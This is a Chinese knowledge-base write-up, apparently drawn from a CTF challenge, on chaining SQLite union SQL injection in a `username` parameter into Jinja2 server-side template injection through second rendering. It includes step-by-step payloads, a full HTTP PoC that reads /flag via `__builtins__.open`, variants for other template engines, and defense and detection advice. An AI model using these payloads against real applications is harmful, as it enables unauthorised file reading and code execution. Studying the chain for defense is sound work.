---
id: web-generic-ssti-sqli-union-value-jinja-second-render-file-read
title: 游戏通关接口 SQL 注入的 union 回显列被 Jinja 模板二次渲染：注入 {{...}} 让 SQL 结果直达 SSTI 读文件
type: scenario
domain: web
path: web/generic/ssti
technique: sqli-union-value-jinja-second-render-ssti
tags:
- sqli
- ssti
- jinja2
- sqlite
- union
- second-order
- file-read
- flask
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1130
  verified_at: '2026-12-13T07:49:23+08:00'
  notes: 已对照15541原文及9张图逐张核对；三列union回显sqlite_version、sqlite_master取建表语句与表名、第三列Jinja表达式二次渲染读/flag与图04-06一致，PoC与原文、卡片无比赛名；未复跑环境
url: /docs/web/generic/ssti/web-generic-ssti-sqli-union-value-jinja-second-render-file-read/
draft: false
kb_aliases:
- SQL 注入结果模板二次渲染
- SQLi 到 SSTI
- union 注入 SSTI
- 二次渲染模板注入
- SQL 回显位 SSTI
---

## 一句话结论

当接口把 SQL 查询结果（如游戏最高分）直接拼进模板字符串再渲染（`render_template_string("... " + value + " ...")`）时，先通过 `username` 参数的 SQLite 单引号 union 注入把 Jinja 表达式写进回显列，该表达式会在模板渲染阶段被求值，SQL 注入因此升级为 SSTI 任意文件读取/命令执行。

## 原理

- 入口 `/snake_win?username=` 把用户名拼进 SQL（单引号可闭合），查询结果有三列且第三列（best_time）回显在页面 “Your best time: <值> seconds”.
- 应用没有把数据库值当纯数据输出，而是把它拼进 Jinja 模板源串后再渲染；模板引擎会把 `{{ ... }}` 当代码求值——SQL 注入提供的字符串因此获得了模板执行上下文。
- SQLite 的 `union select` 要求列数一致；先用 `-1'union select 1,2,sqlite_version()--+` 确认三列且第三列可回显，再用 `sqlite_master` 取表结构、表名。
- 把 Jinja 读文件载荷放进第三列：`-1'union select 1,2,"{{x.__init__.__globals__['__builtins__'].open('/flag','r').read()}}" --+`，渲染结果直接把文件内容写进 “Your best time:” 处。
- 根因是两次“数据当代码”：SQL 参数未参数化 + 查询结果被当模板源。单独 SQLi 只能读库；叠加二次渲染后可读任意文件/执行命令。

## 触发条件

- 存在单引号可注入的 SQL 查询（本例 SQLite，三列 union 回显）。
- 查询结果中的某个回显字段被拼接进模板引擎（Jinja2/Twig/Freemarker/Velocity 等）后渲染，而不是作为变量转义输出。
- 能通过业务条件到达该接口（本例需先达到游戏通关分数，可用自动化脚本完成；接口本身无鉴权）。

## 利用步骤

1. 确认注入与列数：`username=-1'union select 1,2,sqlite_version()--+`，页面回显 SQLite 版本。
2. 读结构：`-1'union select 1,2,(select sql from sqlite_master limit 0,1)--+` 得到建表语句；`-1'union select 1,2,(select group_concat(tbl_name) from sqlite_master)--+` 列出表。
3. 在第三列注入 Jinja 表达式读取文件或执行命令，例如读取 `/flag`。
4. 观察回显位置是否输出渲染后的结果（而非原样字符串）——能出文件内容即确认模板二次渲染。

## PoC

```http
GET /snake_win?username=-1%27union%20select%201,2,%22%7B%7Bx.__init__.__globals__%5B%27__builtins__%27%5D.open(%27/flag%27,%27r%27).read()%7D%7D%22--+ HTTP/1.1
Host: target:5000
```

响应片段（“Your best time:” 处回显文件内容）：

```text
Congratulations, -1' union select 1,2,"{{...}}"-- !
You have won the game!
Your best time: flag{...} seconds
```

## 变体与关联

- 回显列被其他模板引擎渲染时，换成对应语法：Twig `{{...}}`、Freemarker `${...}`、Velocity `#set`/`$class.inspect`。
- 同一模式也出现在“SQL 结果写入日志/邮件/错误页后被模板渲染”的二阶场景（存储型二次渲染）。
- 关联：MySQL 环境用 f-string 拼接 + hex union 写 session 再渲染的同类链见 [[web-generic-sqli-backslash-quote-blacklist-hex-union-session-ssti]]；SSTI 沙箱绕过与读文件技巧见 [[web-python-ssti-jinja2-flask-globals-rce]]。
- 边界：查询结果以参数方式传入模板变量（`render_template("t", v=value)`）或做了 HTML 转义时，`{{...}}` 不会被求值，本链失效。

## 检测与防御

- 防御：SQL 一律参数化；数据库取出的值只能作为模板变量传入，禁止拼接进模板源；对模板渲染入口做白名单，不渲染任何用户/数据库可控字符串。
- 检测：SQL 注入 payload 中出现 `{{`/`}}`/`${` 等模板定界符，或 union select 的字符串列包含模板语法；访问日志中 `username` 参数含闭合引号 + union。
- 加固：WAF 只作纵深防御；渲染引擎开启自动转义并把模板创建与数据传递分离。
